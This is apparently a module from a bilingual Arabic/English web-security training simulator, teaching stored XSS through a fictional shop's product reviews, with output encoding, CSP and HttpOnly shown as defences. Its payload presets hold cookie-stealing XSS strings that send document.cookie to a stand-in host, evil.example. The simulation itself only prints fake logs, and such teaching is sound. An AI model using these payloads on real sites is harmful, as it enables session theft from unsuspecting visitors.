// المحطة 4 — XSS مخزّن في تقييمات المنتج.
// الفكرة: الكود بيتخزن في القاعدة ويتنفّذ في متصفح كل زائر للصفحة، مش في متصفح
// المهاجم. الدفاع: ترميز المخرجات حسب السياق + سياسة أمان المحتوى (CSP).
SEC.define({
  num: 4, cat: 'web', icon: SEC.ICON.web,
  title: { ar: 'XSS مخزّن: تقييم منتج يسرق جلسات الزوار', en: 'Stored XSS: a product review that steals visitors\' sessions' },
  subtitle: { ar: 'سكربتك بيتنفّذ في متصفح غيرك', en: 'your script runs in someone else\'s browser' },
  card: {
    ar: 'تكتب تقييمًا فيه وسم script، فيتخزّن زي ما هو. كل زائر يفتح صفحة المنتج ينفّذ الكود في متصفحه، وكوكي الجلسة بتاعته تتبعت للمهاجم.',
    en: 'You post a review containing a script tag and it is stored verbatim. Every visitor who opens the product page runs that code in their browser and their session cookie travels to the attacker.'
  },
  fact: {
    ar: 'الصفحة بتبني HTML بدمج نص التقييم كما هو: <code>&lt;div class="review"&gt;$body&lt;/div&gt;</code>. المتصفح ما بيفرّقش بين HTML اللي كتبه المطوّر والHTML اللي كتبه المستخدم — كله بيتنفّذ. الكوكي هنا مش HttpOnly، فـ document.cookie بيقراها. أي زائر = جلسة مسروقة.',
    en: 'The page builds HTML by pasting the review text as-is: <code>&lt;div class="review"&gt;$body&lt;/div&gt;</code>. The browser does not distinguish developer HTML from user HTML, so it all executes. The cookie here is not HttpOnly, so document.cookie reads it. Every visitor equals one stolen session.'
  },
  tryThis: {
    ar: 'شغّل الحمولة: هتظهر رسالة إن التقييم اتحفظ، وبعدها زائر بيفتح الصفحة والكوكي بتاعته بتوصل لسجل المهاجم. فعّل الدفاع: نفس التقييم بيتعرض كنص، وCSP بتمنع أي سكربت مش من الموقع.',
    en: 'Run the payload: the review is saved, then a visitor opens the page and their cookie lands in the attacker log. Switch the defence on: the same review shows as text, and the CSP blocks any script that is not from the site itself.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> XSS مش «إزعاج»: هو تنفيذ كود في جلسة غيرك. الدفاع الأساسي <b>ترميز المخرجات حسب السياق</b>، و<b>CSP</b> طبقة تانية بتقلّل الأثر، و<b>HttpOnly</b> بيمنع سرقة الكوكي بس مش بيمنع XSS نفسه.',
    en: '<b>Takeaway:</b> XSS is not a nuisance; it is code running inside someone else\'s session. The primary control is <b>contextual output encoding</b>; <b>CSP</b> is a second layer that limits the blast radius, and <b>HttpOnly</b> blocks cookie theft without stopping XSS itself.'
  },
  source: { label: 'OWASP Top 10:2025 — A05 Injection (Cross-site Scripting)', url: 'https://owasp.org/Top10/2025/A05_2025-Injection/' },
  mitre: 'T1059.007',
  target: {
    name: { ar: 'متجر نور — تقييمات المنتج', en: 'Noor Shop — product reviews' },
    url: 'https://shop.example/product/7#reviews',
    stack: { ar: 'PHP 8.3، التقييمات تُخزّن وتُعرض بدون ترميز', en: 'PHP 8.3, reviews stored and rendered without encoding' },
    holds: { ar: 'جلسات الزوار (كوكي sid بدون HttpOnly)', en: 'visitor sessions (sid cookie without HttpOnly)' }
  },
  control: {
    name: { ar: 'ترميز المخرجات حسب السياق + CSP', en: 'Contextual output encoding + CSP' },
    layer: { ar: 'طبقة العرض (HTML)', en: 'the rendering layer' },
    how: {
      ar: 'النص بيتحوّل قبل الطباعة: < تصبح &lt; و> تصبح &gt; و" تصبح &quot;، فيظهر كنص عادي مش كوسم. وCSP بـ script-src \'self\' بتمنع تنفيذ أي سكربت مضمّن حتى لو الترميز فشل في مكان تاني.',
      en: 'The text is converted before printing: < becomes &lt;, > becomes &gt;, " becomes &quot;, so it appears as characters rather than markup. A CSP of script-src \'self\' blocks inline script execution even if encoding is missed somewhere else.'
    }
  },
  payload: {
    label: { ar: 'نص التقييم', en: 'review text' },
    value: "<script>new Image().src='//evil.example/c?d='+document.cookie<\/script>",
    presets: [
      { label: { ar: 'سرقة الكوكي', en: 'steal the cookie' }, value: "<script>new Image().src='//evil.example/c?d='+document.cookie<\/script>" },
      { label: { ar: 'صورة onerror', en: 'img onerror' }, value: "<img src=x onerror=\"fetch('//evil.example/s?c='+document.cookie)\">" },
      { label: { ar: 'تقييم عادي', en: 'ordinary review' }, value: 'المنتج ممتاز والتوصيل كان سريع.' }
    ]
  },
  metrics: [
    { key: 'victims', label: { ar: 'زوار نفّذوا الكود', en: 'visitors who ran it' } },
    { key: 'cookies', label: { ar: 'كوكيز مسروقة', en: 'cookies captured' } },
    { key: 'csp', label: { ar: 'حجب CSP', en: 'CSP blocks' } }
  ],
  run: function (p) {
    var pl = (p.payload || '').trim();
    var hasScript = /<script|onerror\s*=|onload\s*=/i.test(pl);
    var lines = [], verdict, state = [], metrics;

    if (!p.defended) {
      lines.push({ k: 'req', t: 'POST /product/7/review  Content-Type: application/x-www-form-urlencoded' });
      lines.push({ k: 'req', t: 'body=' + pl.slice(0, 96) });
      lines.push({ k: 'res', t: 'HTTP/1.1 201 Created  ·  review stored' });
      lines.push({ k: 'log', t: 'db  INSERT INTO reviews(product_id, body) VALUES (7, \'' + pl.slice(0, 64) + '\')' });
      if (hasScript) {
        lines.push({ k: 'log', t: 'web  203.0.113.77 GET /product/7 200  — a visitor opened the page (sid=k3f9…, no HttpOnly)' });
        lines.push({ k: 'log', t: 'browser  inline script executed  ·  document.cookie = "sid=k3f9…; theme=dark"' });
        lines.push({ k: 'log', t: 'attacker  GET /c?d=sid%3Dk3f9…  200  ← the cookie landed in the attacker log' });
        lines.push({ k: 'note', t: { ar: 'التقييم اتخزن كما هو: reviews.body فيه وسم script، وكل زائر بياخده في HTML الصفحة.', en: 'The review was stored as-is: reviews.body holds a script tag, and every visitor receives it inside the page HTML.' } });
        lines.push({ k: 'note', t: { ar: 'مفيش أي شيء غلط في متصفح الزائر: الصفحة نفسها هي اللي بعتت الكود.', en: 'Nothing is wrong with the visitor\'s browser: the page itself delivered the code.' } });
        verdict = { ok: true, text: { ar: 'كل زائر للصفحة نفّذ السكربت، وكوكي جلسته اتسجل عند المهاجم.', en: 'Every visitor to the page ran the script, and each session cookie was logged by the attacker.' } };
        state = [
          { k: 'stored', v: 'reviews#9821 body=<script>…<\/script>' },
          { k: 'rendered', v: '<div class="review"><script>…<\/script></div>' },
          { k: 'victim_cookie', v: 'sid=k3f9c7a1… (no HttpOnly, SameSite unset)' },
          { k: 'attacker_log', v: '203.0.113.44 GET /c?d=sid%3Dk3f9c7a1… 200' },
          { k: 'sessions_taken', v: '1 (of 1 visitor)' }
        ];
        metrics = { victims: '1', cookies: '1', csp: '0' };
      } else {
        lines.push({ k: 'res', t: 'HTTP/1.1 200 OK  ·  review renders as plain text' });
        lines.push({ k: 'log', t: 'web  GET /product/7 200  — 0 scripts found in body' });
        lines.push({ k: 'note', t: { ar: 'تقييم عادي: مفيش كود، فمفيش تنفيذ. الحقن محتاج وسم HTML أو سمة حدث.', en: 'An ordinary review: no code, so nothing executes. Injection needs a tag or an event attribute.' } });
        verdict = { ok: false, text: { ar: 'نص عادي بدون كود، فما حصلش تنفيذ.', en: 'Plain text with no code, so nothing executed.' } };
        state = [{ k: 'stored', v: 'reviews#9822 body="' + pl.slice(0, 40) + '"' }];
        metrics = { victims: '0', cookies: '0', csp: '0' };
      }
    } else {
      lines.push({ k: 'req', t: 'POST /product/7/review  Content-Type: application/x-www-form-urlencoded' });
      lines.push({ k: 'req', t: 'body=' + pl.slice(0, 96) });
      lines.push({ k: 'res', t: 'HTTP/1.1 201 Created  ·  review stored, encoded' });
      lines.push({ k: 'log', t: 'app  encode_html(body) → &lt;script&gt;new Image()…&lt;/script&gt;' });
      lines.push({ k: 'log', t: 'web  Content-Security-Policy: default-src \'self\'; script-src \'self\'; object-src \'none\'' });
      if (hasScript) {
        lines.push({ k: 'log', t: 'browser  CSP violation: refused to execute inline script (script-src-elem)' });
      }
      lines.push({ k: 'res', t: 'HTTP/1.1 200 OK  ·  the visitor sees literal text: <script>new Image()…<\/script>' });
      lines.push({ k: 'note', t: { ar: 'الترميز خلّى الوسم نصًا، وCSP منعت التنفيذ كطبقة تانية. والكوكي HttpOnly كمان في التحديث ده.', en: 'Encoding turned the tag into text, and the CSP blocked execution as a second layer. The cookie is HttpOnly as well.' } });
      verdict = { ok: false, text: { ar: 'النص اتعرض كما هو مكتوب، والسكربت ما اتنفّذش: صفر جلسات اتسرقت.', en: 'The text displayed literally and no script ran: zero sessions taken.' } };
      state = [
        { k: 'stored', v: 'reviews#9823 body="&lt;script&gt;new Image()…&lt;/script&gt;"' },
        { k: 'rendered_text', v: '<script>new Image().src=…<\/script>  (shown as text)' },
        { k: 'csp', v: "script-src 'self' → inline blocked" },
        { k: 'cookie_flags', v: 'HttpOnly; Secure; SameSite=Lax' },
        { k: 'sessions_taken', v: '0' }
      ];
      metrics = { victims: '0', cookies: '0', csp: hasScript ? '1' : '0' };
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
